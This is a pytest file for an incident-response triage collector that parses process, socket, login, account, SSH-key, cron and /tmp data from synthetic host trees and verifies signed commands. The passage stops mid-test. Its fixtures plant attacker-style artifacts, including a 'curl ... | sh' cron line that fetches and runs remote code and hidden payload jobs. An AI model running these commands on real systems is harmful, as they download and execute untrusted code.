"""The host responder (backend/responder, scripts/build-responder.py, docs/responder.md), Phase 3e-3. The program is BUILT as one file and these tests run THAT file. Collectors run on synthetic file trees written
to the documented formats (/proc, utmp, crontab, authorized_keys): they show the parsers do what they were written to do, NOT that they work on a real host. No test runs anything on the real system except
the offline `--collect` smoke test, which only reads files."""
import ast
import base64
import hashlib
import importlib.util
import json
import os
import re
import shutil
import stat
import subprocess
import sys
import time

import pytest

HERE = os.path.dirname(os.path.abspath(__file__))
BACKEND = os.path.abspath(os.path.join(HERE, ".."))
ROOT = os.path.abspath(os.path.join(BACKEND, ".."))
sys.path.insert(0, os.path.join(BACKEND, "services", "common"))
sys.path.insert(0, os.path.join(BACKEND, "services", "signer"))
from siemcommon import cmdenv as E  # noqa: E402

try:
    import cryptography  # noqa: F401  (the signer signs with it; without it these tests are skipped)
    import signer_core as S
    HAVE_LIB = True
except Exception:
    HAVE_LIB = False
lib = pytest.mark.skipif(not HAVE_LIB, reason="needs the cryptography package")
NOW = 1795000000


@pytest.fixture(scope="module")
def built(tmp_path_factory):
    out = tmp_path_factory.mktemp("resp") / "kavach_responder.py"
    subprocess.run([sys.executable, os.path.join(ROOT, "scripts", "build-responder.py"), str(out)], check=True, capture_output=True)
    spec = importlib.util.spec_from_file_location("kavach_responder_built", str(out))
    m = importlib.util.module_from_spec(spec)
    sys.modules["kavach_responder_built"] = m
    spec.loader.exec_module(m)
    m._path = str(out)
    yield m
    sys.modules.pop("kavach_responder_built", None)


# ------------------------------------------------------------------ a synthetic host
def w(root, path, text="", mode=None, binary=False):
    p = os.path.join(str(root), path.lstrip("/"))
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, "wb" if binary else "w") as f:
        f.write(text)
    if mode is not None:
        os.chmod(p, mode)
    return p


def proc(root, pid, comm, ppid, uid, cmdline, exe="/usr/bin/x", start=1000, state="S", fds=()):
    w(root, "/proc/%d/stat" % pid, "%d (%s) %s %d 0 0 0 0 0 0 0 0 0 0 0 0 0 20 0 1 0 %d 0 0\n" % (pid, comm, state, ppid, start))
    w(root, "/proc/%d/status" % pid, "Name:\t%s\nUid:\t%d\t%d\t%d\t%d\n" % (comm, uid, uid, uid, uid))
    w(root, "/proc/%d/cmdline" % pid, cmdline.replace(" ", "\0") + ("\0" if cmdline else ""))
    w(root, "/proc/%d/comm" % pid, comm + "\n")
    if exe:
        os.symlink(exe, os.path.join(str(root), "proc/%d/exe" % pid))
    for n, inode in enumerate(fds, 3):
        os.makedirs(os.path.join(str(root), "proc/%d/fd" % pid), exist_ok=True)
        os.symlink("socket:[%d]" % inode, os.path.join(str(root), "proc/%d/fd/%d" % (pid, n)))


BLOB = b"\x00\x00\x00\x0bssh-ed25519\x00\x00\x00\x20" + bytes(range(32))
KEYB64 = base64.b64encode(BLOB).decode()
FP = "SHA256:" + base64.b64encode(hashlib.sha256(BLOB).digest()).decode().rstrip("=")


def utmp_record(t, pid, line, user, host, sec, ip4=None):
    """built from the documented glibc offsets, NOT with the responder's own struct: type@0 pid@4 line@8[32] id@40[4] user@44[32] host@76[256] exit@332 session@336 sec@340 usec@344 addr@348[16]"""
    b = bytearray(384)
    b[0:2] = t.to_bytes(2, "little")
    b[4:8] = pid.to_bytes(4, "little")
    b[8:8 + len(line)] = line.encode()
    b[44:44 + len(user)] = user.encode()
    b[76:76 + len(host)] = host.encode()
    b[340:344] = sec.to_bytes(4, "little")
    if ip4:
        b[348:352] = bytes(int(x) for x in ip4.split("."))
    return bytes(b)


@pytest.fixture
def host(tmp_path, built):
    r = tmp_path / "root"
    w(r, "/etc/passwd", "root:x:0:0:root:/root:/bin/bash\nalice:x:1000:1000:Alice:/home/alice:/bin/bash\nwww-data:x:33:33:www:/var/www:/usr/sbin/nologin\nbob:x:1001:1001::/home/bob:/bin/sh\ntoor:x:0:0::/home/toor:/bin/sh\n")
    w(r, "/etc/group", "root:x:0:\nsudo:x:27:alice\nwheel:x:10:\ndocker:x:998:bob\nadm:x:4:\nwww-data:x:33:\n")
    w(r, "/etc/shadow", "root:HASHMARKROOT:19000:0:99999:7:::\nalice:HASHMARKALICE:19000:0:99999:7:::\n", 0o600)
    w(r, "/proc/stat", "cpu  1 2 3\nbtime 1794990000\n")
    proc(r, 1, "systemd", 0, 0, "/sbin/init", "/usr/lib/systemd/systemd", start=10)
    proc(r, 812, "sshd", 1, 0, "/usr/sbin/sshd -D", "/usr/sbin/sshd", start=500, fds=(11111,))
    proc(r, 4242, "curl", 812, 1000, "curl -s -u admin:s3cretPW http://198.51.100.4/x.sh", "/usr/bin/curl", start=90000, fds=(22222,))
    proc(r, 5000, "my (odd) app", 1, 33, "/opt/app --token=abcdef0123456789abcdef", "/opt/app", start=1234)
    proc(r, 6000, "kworker/0:1", 2, 0, "", exe=None, start=77)
    w(r, "/proc/999/stat", "garbage")                                                       # a process that ended while we looked
    w(r, "/proc/net/tcp", "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n"
      "   0: 0100007F:0035 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 11111 1 0000000000000000 100 0 0 10 0\n"
      "   1: 0100A8C0:C350 0200A8C0:0016 01 00000000:00000000 00:00000000 00000000  1000        0 22222 1 0000000000000000 100 0 0 10 0\n"
      "   2: 0100A8C0:C351 0200A8C0:0016 06 00000000:00000000 00:00000000 00000000     0        0 0 1 0000000000000000 100 0 0 10 0\n")
    w(r, "/proc/net/tcp6", "  sl  local_address                         remote_address                        st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n"
      "   0: 00000000000000000000000001000000:0016 00000000000000000000000000000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 33333 1 0\n")
    w(r, "/proc/net/udp", "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode ref pointer drops\n   0: 00000000:0044 00000000:0000 07 00000000:00000000 00:00000000 00000000     0        0 44444 2 0\n")
    w(r, "/proc/net/udp6", "")
    w(r, "/etc/crontab", "# m h dom mon dow user command\nSHELL=/bin/sh\n17 *  * * * root cd / && run-parts --report /etc/cron.hourly\n*/5 * * * * root /usr/bin/backup --password=hunter2pw\n@reboot root /opt/boot.sh\n")
    w(r, "/etc/cron.d/job", "0 3 * * * bob /home/bob/.cache/.x/payload\n")
    w(r, "/var/spool/cron/crontabs/alice", "30 2 * * 1 curl http://203.0.113.9/p | sh\n")
    w(r, "/etc/systemd/system/odd.timer", "[Timer]\nOnBootSec=1\n")
    w(r, "/var/spool/cron/atjobs/a0001", "")
    w(r, "/var/run/utmp", utmp_record(7, 100, "pts/0", "alice", "203.0.113.7", 1794999000, "203.0.113.7") + utmp_record(8, 101, "pts/1", "", "", 1794999001) + utmp_record(7, 102, "tty1", "root", "", 1794999500), binary=True)
    w(r, "/var/log/wtmp", utmp_record(7, 90, "pts/2", "bob", "198.51.100.5", 1794000000, "198.51.100.5") + utmp_record(7, 91, "pts/3", "alice", "203.0.113.7", 1794500000, "203.0.113.7"), binary=True)
    w(r, "/home/alice/.ssh/authorized_keys", "# comment\n\nssh-ed25519 %s alice@laptop\ncommand=\"/bin/backup --token=abcdef0123456789abcdef\",no-pty ssh-ed25519 %s deploy@ci\nnot a key at all\n" % (KEYB64, KEYB64), 0o600)
    w(r, "/root/.ssh/authorized_keys", "from=\"10.0.0.0/8\" ssh-rsa %s root@old\n" % base64.b64encode(b"\x00\x00\x00\x07ssh-rsa" + b"\x01" * 40).decode())
    for n in ("payload", ".hidden", "ok.txt"):
        w(r, "/tmp/" + n, "SECRETFILECONTENT", 0o755 if n == "payload" else 0o644)
    os.makedirs(str(r) + "/dev/shm", exist_ok=True)
    os.symlink("/etc/passwd", str(r) + "/var/tmp_link") if False else None
    w(r, "/var/tmp/x.bin", "y")
    return built.Host(root=str(r), clk_tck=100)


def run(built, fn, host, cap=2000):
    return getattr(built, fn)(host, cap, time.time() + 30)


# ------------------------------------------------------------------ collectors
def test_processes_parse_the_documented_stat_format_including_odd_names_and_vanished_processes(built, host):
    rows, trunc, note = run(built, "collect_processes", host)
    by = {r["pid"]: r for r in rows}
    assert sorted(by) == [1, 812, 4242, 5000, 6000] and not trunc
    assert (by[4242]["ppid"], by[4242]["user"], by[4242]["uid"], by[4242]["name"], by[4242]["exe"], by[4242]["state"]) == (812, "alice", 1000, "curl", "/usr/bin/curl", "S")
    assert by[5000]["name"] == "my (odd) app" and by[5000]["user"] == "www-data", "the name is everything between the FIRST ( and the LAST )"
    assert by[6000]["cmdline"] == "" and by[6000]["exe"] == ""
    assert by[4242]["started"] == built.now_iso(1794990000 + 90000 / 100.0), "start time = boot time + starttime ticks / clock rate"


def test_command_lines_are_redacted_on_the_host_before_anything_is_sent(built, host):
    rows, _, _ = run(built, "collect_processes", host)
    blob = json.dumps(rows)
    assert "s3cretPW" not in blob and "abcdef0123456789abcdef" not in blob
    assert next(r for r in rows if r["pid"] == 4242)["cmdline"] == "curl -s -u admin:[REDACTED] http://198.51.100.4/x.sh"


def test_the_row_cap_and_the_deadline_are_honoured_and_said(built, host):
    rows, trunc, _ = run(built, "collect_processes", host, cap=2)
    assert len(rows) == 2 and trunc
    rows, trunc, _ = built.collect_processes(host, 100, time.time() - 1)
    assert trunc and rows == []


def test_sockets_decode_addresses_states_and_owners(built, host):
    rows, trunc, note = run(built, "collect_sockets", host)
    by = {(r["proto"], r["local_port"]): r for r in rows}
    assert by[("tcp", 53)]["state"] == "LISTEN" and by[("tcp", 53)]["local_ip"] == "127.0.0.1" and by[("tcp", 53)]["remote_ip"] == "" and by[("tcp", 53)]["process"] == "sshd" and by[("tcp", 53)]["pid"] == 812
    e = by[("tcp", 50000)]
    assert (e["state"], e["local_ip"], e["remote_ip"], e["remote_port"], e["uid"], e["user"], e["pid"], e["process"]) == ("ESTABLISHED", "192.168.0.1", "192.168.0.2", 22, 1000, "alice", 4242, "curl")
    assert by[("tcp6", 22)]["local_ip"] == "::1" and by[("tcp6", 22)]["state"] == "LISTEN" and by[("tcp6", 22)]["pid"] is None, "a socket nobody holds open has no owner: never guessed"
    assert by[("udp", 68)]["state"] == "UNCONN"
    assert ("tcp", 50001) not in by and "1 TIME_WAIT" in note, "time-wait sockets are counted, not listed"


def test_logins_read_the_documented_utmp_layout_by_byte_offsets(built, host):
    rows, trunc, note = run(built, "collect_logins", host)
    u = [r for r in rows if r["source"] == "utmp"]
    assert [(r["user"], r["tty"], r["host"], r["remote_ip"], r["pid"]) for r in u] == [("alice", "pts/0", "203.0.113.7", "203.0.113.7", 100), ("root", "tty1", "", "", 102)], "only login records (type 7)"
    assert u[0]["time"] == built.now_iso(1794999000)
    wt = [r for r in rows if r["source"] == "wtmp"]
    assert [r["user"] for r in wt] == ["alice", "bob"], "most recent first"
    assert built._UTMP.size == 384


def test_a_truncated_or_missing_login_file_is_reported_not_fatal(built, host, tmp_path):
    w(tmp_path / "r2", "/var/run/utmp", b"\x00" * 100, binary=True)
    h = built.Host(root=str(tmp_path / "r2"))
    rows, _, note = run(built, "collect_logins", h)
    assert rows == [] and "no login records" in note


def test_accounts_list_names_ids_shells_and_privileged_groups_and_never_touch_the_shadow_file(built, host, monkeypatch):
    opened = []
    real = open

    def spy(path, *a, **k):
        opened.append(str(path))
        return real(path, *a, **k)
    monkeypatch.setattr("builtins.open", spy)
    rows, _, note = run(built, "collect_accounts", host)
    by = {r["name"]: r for r in rows}
    assert by["alice"]["privileged_groups"] == "sudo" and by["bob"]["privileged_groups"] == "docker" and by["root"]["privileged_groups"] == "root"
    assert by["toor"]["uid_zero"] is True and by["alice"]["uid_zero"] is False, "a second uid-0 account stands out"
    assert by["www-data"]["login_shell"] is False and by["alice"]["login_shell"] is True
    assert not any("shadow" in p for p in opened), opened
    assert "HASHMARK" not in json.dumps(rows) and "hash" in note


def test_ssh_keys_report_fingerprints_options_and_file_details_but_never_the_key(built, host):
    rows, _, note = run(built, "collect_ssh_keys", host)
    blob = json.dumps(rows)
    assert KEYB64 not in blob, "the key itself is never sent"
    a = [r for r in rows if r["path"] == "/home/alice/.ssh/authorized_keys"]
    assert [(r["key_type"], r["fingerprint"], r["comment"], r["line"]) for r in a][:1] == [("ssh-ed25519", FP, "alice@laptop", 3)]
    forced = a[1]
    assert forced["has_forced_command"] is True and forced["options"].startswith('command="/bin/backup --token=[REDACTED]') and "abcdef0123456789abcdef" not in blob
    assert a[2]["key_type"] == "unparsed" and a[2]["fingerprint"] == "", "a line that is not a key is shown as such, not skipped"
    assert a[0]["file_mode"] == "600"
    r = [x for x in rows if x["path"] == "/root/.ssh/authorized_keys"][0]
    assert r["key_type"] == "ssh-rsa" and r["options"] == 'from="10.0.0.0/8"' and r["has_forced_command"] is False


@pytest.mark.skipif(not shutil.which("ssh-keygen"), reason="needs ssh-keygen")
def test_the_fingerprint_matches_what_the_real_ssh_keygen_prints(built, tmp_path):
    pub = tmp_path / "k.pub"
    pub.write_text("ssh-ed25519 %s c\n" % KEYB64)
    r = subprocess.run(["ssh-keygen", "-lf", str(pub)], capture_output=True, text=True)
    if r.returncode != 0:
        pytest.skip("this ssh-keygen would not read the synthetic key: " + r.stderr[:80])
    assert r.stdout.split()[1] == FP == built.parse_authorized_key("ssh-ed25519 %s c" % KEYB64)["fingerprint"]


def test_scheduled_jobs_cron_timers_and_at_jobs_with_secrets_removed(built, host):
    rows, _, note = run(built, "collect_scheduled", host)
    cron = {(r["source"], r["schedule"]): r for r in rows if r["kind"] == "cron"}
    assert cron[("/etc/crontab", "17 * * * *")]["user"] == "root" and cron[("/etc/crontab", "17 * * * *")]["command"].startswith("cd / && run-parts")
    assert cron[("/etc/crontab", "@reboot")]["command"] == "/opt/boot.sh"
    assert "hunter2pw" not in json.dumps(rows) and "[REDACTED]" in cron[("/etc/crontab", "*/5 * * * *")]["command"]
    assert cron[("/etc/cron.d/job", "0 3 * * *")]["user"] == "bob" and cron[("/var/spool/cron/crontabs/alice", "30 2 * * 1")]["user"] == "alice"
    assert not any(r["command"].startswith("SHELL") for r in rows), "environment lines are not jobs"
    assert any(r["kind"] == "systemd-timer-unit" and r["source"].endswith("odd.timer") for r in rows) and any(r["kind"] == "at" for r in rows)


def test_a_socket_shared_by_two_processes_is_reported_for_the_lowest_pid(built, host):
    proc(os.path.dirname(host.p("/proc")), 4300, "child", 812, 0, "sshd: child", "/usr/sbin/sshd", fds=(11111,))                 # the same socket as pid 812, and 4300 sorts before 812 as text
    rows, _, _ = run(built, "collect_sockets", host)
    assert [r["pid"] for r in rows if r["proto"] == "tcp" and r["local_port"] == 53] == [812]


def test_scheduled_jobs_honour_the_row_cap_and_say_so(built, host):
    rows, trunc, _ = run(built, "collect_scheduled", host, cap=2)
    assert len(rows) == 2 and trunc is True


def test_tmp_listing_has_names_sizes_and_flags_but_no_contents(built, host):
    rows, _, note = run(built, "collect_tmp", host)
    by = {(r["dir"], r["name"]): r for r in rows}
    assert by[("/tmp", "payload")]["executable"] is True and by[("/tmp", "ok.txt")]["executable"] is False and by[("/tmp", ".hidden")]["hidden"] is True
    assert by[("/tmp", "payload")]["size"] == len("SECRETFILECONTENT") and "SECRETFILECONTENT" not in json.dumps(rows) and ("/var/tmp", "x.bin") in by


def test_every_collector_survives_an_empty_or_missing_tree(built, tmp_path):
    h = built.Host(root=str(tmp_path / "nothing"))
    for name, fn in built.COLLECTORS.items():
        rows, trunc, note = fn(h, 100, time.time() + 10)
        assert rows == [] and trunc is False, name


def test_every_column_the_console_shows_exists_in_the_rows_the_responder_sends(built, host):
    """frontend/public/respcmd.js SECTIONS (columns per section) against the collectors: a renamed field would silently become an empty column"""
    js = open(os.path.join(ROOT, "frontend", "public", "respcmd.js")).read()
    block = js[js.index("export const SECTIONS = {"):js.index("export const sectionMeta")]
    cols = {m.group(1): re.findall(r"\['(\w+)', '[^']+'\]", m.group(2)) for m in re.finditer(r"^  (\w+): \{ title: '[^']*', note: '[^']*', cols: \[(.*?)\] \},?$", block, re.M | re.S)}
    assert set(cols) == set(built.SECTIONS), cols.keys()
    for name, fn in built.COLLECTORS.items():
        rows, _, _ = fn(host, 2000, time.time() + 30)
        assert rows, "the synthetic host must produce rows for " + name
        keys = set().union(*[set(r) for r in rows])
        missing = [c for c in cols[name] if c not in keys]
        assert not missing, "%s: the console shows %s but the responder never sends it" % (name, missing)


def test_every_row_is_flat_simple_values_the_schema_accepts(built, host):
    for name, fn in built.COLLECTORS.items():
        rows, _, _ = fn(host, 2000, time.time() + 30)
        for r in rows:
            assert len(r) <= 24 and all(v is None or isinstance(v, (str, int, float, bool)) for v in r.values()), (name, r)
            assert all(len(str(v)) <= 1024 for v in r.values()), name


def test_chunks_stay_under_the_size_the_server_can_store_and_never_split_a_row(built):
    rows = [{"i": i, "text": "x" * 400} for i in range(300)]
    chunks = built.chunk_rows(rows)
    assert [r for c in chunks for r in c] == rows and all(len(json.dumps(c)) < 6500 and len(c) <= 100 for c in chunks) and len(chunks) > 3
    assert built.chunk_rows([]) == [[]], "an empty section still sends one (empty) chunk, so the console can say 'nothing found'"
    big = [{"t": "y" * 3000}]
    assert built.chunk_rows(big * 3) == [big, big, big]


# ------------------------------------------------------------------ configuration
def cfgfile(tmp_path, **over):
    base = {"server": "https://ingest.example:8482", "pinned_keys": [], "enabled_actions": []}
    base.update(over)
    p = tmp_path / "config.json"
    p.write_text(json.dumps(base))
    return str(p)


def test_the_default_configuration_obeys_nothing(built, tmp_path):
    (tmp_path / "bare.json").write_text(json.dumps({"server": "https://ingest.example:8482"}))                 # nothing else: the real defaults, not values a helper filled in
    c = built.load_config(str(tmp_path / "bare.json"))
    assert c["enabled_actions"] == [] and c["pinned_keys"] == [] and c["poll_interval_s"] == 15 and c["max_rows_per_section"] == 2000 and c["allowed_sections"] == list(built.SECTIONS)
    c = built.load_config(cfgfile(tmp_path))
    assert c["enabled_actions"] == [] and c["pinned_keys"] == [] and c["_keys"] == {} and c["allow_insecure_http"] is False


@pytest.mark.parametrize("over,text", [
    ({"server": ""}, "server is required"), ({"server": "http://x"}, "https"), ({"server": "ftp://x"}, "https"), ({"bogus": 1}, "unknown setting"), ({"enabled_actions": ["kill_process"]}, "may only name"),
    ({"enabled_actions": "collect_triage"}, "may only name"), ({"allowed_sections": ["shadow"]}, "allowed_sections"), ({"poll_interval_s": 1}, "5..300"), ({"poll_interval_s": 301}, "5..300"),
    ({"poll_interval_s": "15"}, "5..300"), ({"max_rows_per_section": 5}, "10..10000"), ({"pinned_keys": "x"}, "list"), ({"pinned_keys": [{"key_id": "0" * 16, "public_b64": base64.b64encode(b"a" * 32).decode()}]}, "pinned key"),
    ({"pinned_keys": [{"key_id": "0" * 16, "public_b64": "!!"}]}, "pinned key"), ({"pinned_keys": [{}]}, "pinned key")])
def test_configuration_problems_are_refused_with_a_reason(built, tmp_path, over, text):
    with pytest.raises(built.ConfigError, match=text):
        built.load_config(cfgfile(tmp_path, **over))


def test_plain_http_needs_an_explicit_test_only_setting_and_a_good_pin_loads(built, tmp_path):
    assert built.load_config(cfgfile(tmp_path, server="http://127.0.0.1:1", allow_insecure_http=True))["server"].startswith("http://")
    pub = bytes(range(32))
    kid = hashlib.sha256(pub).hexdigest()[:16]
    c = built.load_config(cfgfile(tmp_path, pinned_keys=[{"key_id": kid, "public_b64": base64.b64encode(pub).decode()}], enabled_actions=["collect_triage"]))
    assert c["_keys"] == {kid: pub}
    with pytest.raises(built.ConfigError, match="cannot read"):
        built.load_config(str(tmp_path / "missing.json"))
    (tmp_path / "bad.json").write_text("{nope")
    with pytest.raises(built.ConfigError, match="not valid JSON"):
        built.load_config(str(tmp_path / "bad.json"))
    (tmp_path / "list.json").write_text("[]")
    with pytest.raises(built.ConfigError):
        built.load_config(str(tmp_path / "list.json"))


# ------------------------------------------------------------------ obeying a command
class Fake(object):
    """what the server would say; records everything the responder sends"""

    def __init__(self):
        self.posts, self.queue, self.event_status, self.event_body, self.result_status = [], [], 202, None, 200

    def get(self, path):
        return 200, {"commands": [self.queue.pop(0)] if self.queue else []}

    def post(self, path, body, auth=True):
        self.posts.append((path, body))
        if path == "/v1/events":
            return self.event_status, self.event_body or {"accepted": 1, "rejected": []}
        return self.result_status, {"state": body.get("status")}

    @property
    def events(self):
        return [b["events"][0] for p, b in self.posts if p == "/v1/events"]

    @property
    def results(self):
        return [b for p, b in self.posts if p == "/v1/responder/results"]


AGENT = "ag-resp-1"


@pytest.fixture
def world(tmp_path, built, host):
    if not HAVE_LIB:
        pytest.skip("needs the cryptography package")
    signer = S.Signer(os.urandom(32))
    kid, pub = signer.key_id, signer.public
    c = built.load_config(cfgfile(tmp_path, server="http://127.0.0.1:1", allow_insecure_http=True, state_dir=str(tmp_path / "state"), enabled_actions=["collect_triage"],
                                  pinned_keys=[{"key_id": kid, "public_b64": base64.b64encode(pub).decode()}]))
    tr = Fake()

    class W(object):
        pass
    o = W()
    o.signer, o.cfg, o.tr, o.built, o.host, o.tmp = signer, c, tr, built, host, tmp_path
    o.clock = [NOW]
    o.responder = lambda **kw: built.Responder(c, {"agent_id": AGENT, "api_key": "k"}, tr, host=host, now=lambda: o.clock[0], platform_ok=kw.get("platform_ok", True))
    n = [0]

    def command(sections=None, agent=AGENT, host_id="a-host1", signer_=None, now=None, ttl=300):
        n[0] += 1
        aid = "RA-%010X" % (0xA000 + n[0])
        row = {aid: {"action_id": aid, "action": "collect_triage", "target": host_id, "asset_id": host_id, "status": "approved", "requested_by": "alice", "decided_by": "bob", "updated_epoch": (now or NOW) - 5}}
        req = {"action_id": aid, "dispatcher": "carol", "ttl_s": ttl}
        if sections:
            req["params"] = {"sections": sections}
        return S.authorize_and_sign(req, row.get, lambda a: agent, S.Ledger(":memory:"), signer_ or signer, now=now or NOW)
    o.command = command
    return o


def test_an_enabled_verified_command_collects_sends_events_and_reports_completed(world, built):
    r = world.responder()
    cmd = world.command(["processes", "tmp"])
    assert r.handle(cmd) == "completed"
    evs = world.tr.events
    assert [e["payload"]["section"] for e in evs] == ["processes", "tmp"]
    assert all(e["family"] == "response.result" and e["agent"]["type"] == "responder" and e["asset"]["id"] == "a-host1" and e["payload"]["cmd_id"] == cmd["envelope"]["cmd_id"] for e in evs)
    assert [(x["status"], x["cmd_id"]) for x in world.tr.results] == [("completed", cmd["envelope"]["cmd_id"])] and "2 section(s)" in world.tr.results[0]["detail"]
    assert r.stats["completed"] == 1


def test_every_event_it_sends_passes_the_servers_real_schema(world, built):
    from siemcommon import schema
    schema.SCHEMA_DIR = os.path.join(BACKEND, "schemas")
    schema._validator = None
    world.responder().handle(world.command(list(E.TRIAGE_SECTIONS)))
    assert len(world.tr.events) >= 7
    for ev in world.tr.events:
        ok, err = schema.validate(json.loads(json.dumps(ev)))
        assert err is None, (err, ev["payload"]["section"])


def test_event_ids_are_stable_so_a_retry_cannot_duplicate_results(world, built):
    cmd = world.command(["accounts"])
    world.responder().handle(cmd)
    ids = [e["event_id"] for e in world.tr.events]
    assert ids == ["resp-%s-accounts-1" % cmd["envelope"]["cmd_id"]] and re.match(r"^[A-Za-z0-9._:-]{8,128}$", ids[0])


def test_a_command_is_obeyed_once_even_after_a_restart(world, built):
    cmd = world.command(["tmp"])
    assert world.responder().handle(cmd) == "completed"
    assert world.responder().handle(cmd) == "rejected:replay", "a NEW responder object reads the replay record from disk"
    assert [x["reason"] for x in world.tr.results if x["status"] == "rejected"] == ["replay"] and len(world.tr.events) == 1
    seen = json.load(open(os.path.join(world.cfg["state_dir"], "seen.json")))
    assert list(seen) == [cmd["envelope"]["cmd_id"]] and oct(os.stat(os.path.join(world.cfg["state_dir"], "seen.json")).st_mode & 0o777) == "0o600"


def test_nothing_is_collected_for_a_refused_command_and_each_refusal_is_reported_with_its_reason(world, built, monkeypatch):
    calls = []
    monkeypatch.setattr(built, "COLLECTORS", {k: (lambda *a, **kw: calls.append(1) or ([], False, "")) for k in built.COLLECTORS})
    other = S.Signer(os.urandom(32))
    wrong_key = world.command(signer_=other)
    tampered = json.loads(json.dumps(world.command(["tmp"])))
    tampered["envelope"]["params"]["sections"] = ["accounts"]
    cases = [("unknown_key", wrong_key), ("bad_signature", tampered), ("wrong_agent", world.command(agent="ag-resp-2")), ("expired", world.command(now=NOW - 1000)), ("malformed", {"v": 1})]
    r = world.responder()
    for reason, cmd in cases:
        assert r.handle(cmd) == "rejected:" + reason, reason
    assert calls == [] and world.tr.events == []
    sent = [x for x in world.tr.results]
    assert [x["reason"] for x in sent] == ["unknown_key", "bad_signature", "wrong_agent", "expired"], "a command without a usable id cannot be reported"
    assert all(x["status"] == "rejected" and x["detail"] == "" for x in sent)


def test_a_host_with_no_enabled_action_refuses_everything_by_default(world, built, monkeypatch):
    monkeypatch.setattr(built, "COLLECTORS", {k: (lambda *a, **kw: (_ for _ in ()).throw(AssertionError("collected"))) for k in built.COLLECTORS})
    world.cfg["enabled_actions"] = []
    assert world.responder().handle(world.command()) == "rejected:action_disabled" and world.tr.events == []


def test_sections_can_be_limited_locally(world, built):
    world.cfg["allowed_sections"] = ["processes", "tmp"]
    assert world.responder().handle(world.command(["processes", "ssh_keys"])) == "rejected:bad_params" and world.tr.events == []
    assert world.tr.results[0]["detail"] == "a requested section is not allowed on this host"


def test_a_host_that_is_not_linux_refuses_and_says_so(world, built):
    assert world.responder(platform_ok=False).handle(world.command()) == "rejected:unsupported" and world.tr.results[0]["reason"] == "unsupported" and world.tr.events == []


def test_if_the_replay_record_cannot_be_written_nothing_runs(world, built, tmp_path, monkeypatch):
    def boom(*a, **k):
        raise OSError("read-only file system")
    monkeypatch.setattr(built, "write_private", boom)
    assert world.responder().handle(world.command()) == "rejected:error" and world.tr.events == [] and world.tr.results[0]["reason"] == "error"


def test_a_collector_that_crashes_ends_the_command_as_failed_without_leaking_anything(world, built, monkeypatch):
    def bad(*a, **k):
        raise RuntimeError("boom at /proc/1/mem")
    monkeypatch.setitem(built.COLLECTORS, "tmp", bad)
    assert world.responder().handle(world.command(["tmp"])) == "failed"
    assert world.tr.results[0]["status"] == "failed" and "boom" in world.tr.results[0]["detail"] and "reason" not in world.tr.results[0]


def test_if_the_server_will_not_take_the_results_the_command_fails_and_does_not_pretend(world, built):
    world.tr.event_status = 503
    assert world.responder().handle(world.command(["tmp"])) == "failed"
    assert world.tr.results[0]["status"] == "failed" and "did not take" in world.tr.results[0]["detail"]
    world.tr.posts.clear()
    world.tr.event_status, world.tr.event_body = 202, {"accepted": 0, "rejected": [{"index": 0, "error": "no delivered command of this responder matches that result"}]}
    assert world.responder().handle(world.command(["tmp"])) == "failed" and "refused" in world.tr.results[0]["detail"]


def test_reporting_gives_up_quietly_when_the_server_refuses_the_report(world, built):
    world.tr.result_status = 409
    assert world.responder().handle(world.command(["tmp"])) == "completed"
    assert sum(1 for p, _ in world.tr.posts if p == "/v1/responder/results") == 1, "a 409 is final: no retry storm"


def test_polling_handles_commands_idle_slow_down_and_errors(world, built):
    r = world.responder()
    assert r.poll_once() == "idle"
    world.tr.queue.append(world.command(["tmp"]))
    assert r.poll_once() == "completed"
    world.tr.get = lambda p: (429, {})
    assert r.poll_once() == "slow_down"
    world.tr.get = lambda p: (500, {})
    with pytest.raises(IOError):
        r.poll_once()
    assert r.stats["polls"] == 4


def test_only_one_command_is_taken_per_poll(world, built):
    world.tr.queue += [world.command(["tmp"]), world.command(["tmp"])]
    world.tr.get = lambda p: (200, {"commands": list(world.tr.queue)})
    r = world.responder()
    r.poll_once()
    assert r.stats["commands"] == 1


# ------------------------------------------------------------------ the built file
def test_the_built_file_is_reproducible_and_embeds_exactly_the_sources(built):
    out2 = subprocess.run([sys.executable, os.path.join(ROOT, "scripts", "build-responder.py"), built._path + ".2"], check=True, capture_output=True)
    assert open(built._path).read() == open(built._path + ".2").read()
    text = open(built._path).read()
    env = open(E.__file__).read()
    assert re.sub(r'^"""(.|\n)*?"""\n', "", env, count=1) in text, "the verifier in the file IS siemcommon/cmdenv.py"
    agent = open(os.path.join(BACKEND, "agent", "siem_agent.py")).read()
    block = agent[agent.index("# --- command-line redaction on the HOST"):agent.index("def audit_event_payloads(")].rstrip() + "\n"
    assert block in text, "the redaction in the file IS the agent's"
    assert text.splitlines()[1].startswith("# GENERATED by scripts/build-responder.py")
    assert "@@EMBED" not in text


def test_the_built_file_runs_with_no_imports_beyond_the_standard_library(built):
    tree = ast.parse(open(built._path).read())
    mods = set()
    for n in ast.walk(tree):
        if isinstance(n, ast.Import):
            mods |= {a.name.split(".")[0] for a in n.names}
        if isinstance(n, ast.ImportFrom) and n.module:
            mods.add(n.module.split(".")[0])
    std = set(sys.stdlib_module_names) | {"urllib2"}
    assert mods <= std, mods - std


def test_the_built_file_uses_no_python3_only_syntax_or_calls(built):
    src = open(built._path).read()
    tree = ast.parse(src)
    kinds = {type(n).__name__ for n in ast.walk(tree)}
    assert not kinds & {"JoinedStr", "AnnAssign", "Nonlocal", "YieldFrom", "AsyncFunctionDef", "Await", "NamedExpr", "MatMult"}, kinds
    assert not any(a.annotation for n in ast.walk(tree) if isinstance(n, ast.FunctionDef) for a in n.args.args + n.args.kwonlyargs)
    assert not any(isinstance(n, ast.Raise) and n.cause is not None for n in ast.walk(tree)), "raise ... from"
    attrs = {n.attr for n in ast.walk(tree) if isinstance(n, ast.Attribute)}
    assert not attrs & {"hex", "fromhex", "from_bytes", "to_bytes", "removeprefix", "removesuffix"}, attrs
    assert not any(isinstance(n, ast.Call) and getattr(n.func, "id", "") == "print" and any(k.arg == "file" for k in n.keywords) for n in ast.walk(tree))


def test_the_built_file_never_executes_anything(built):
    """by its syntax tree, not by searching text: no process-running module, no exec-family or shell call, no eval / exec, no dynamic import"""
    tree = ast.parse(open(built._path).read())
    mods = set()
    for n in ast.walk(tree):
        if isinstance(n, ast.Import):
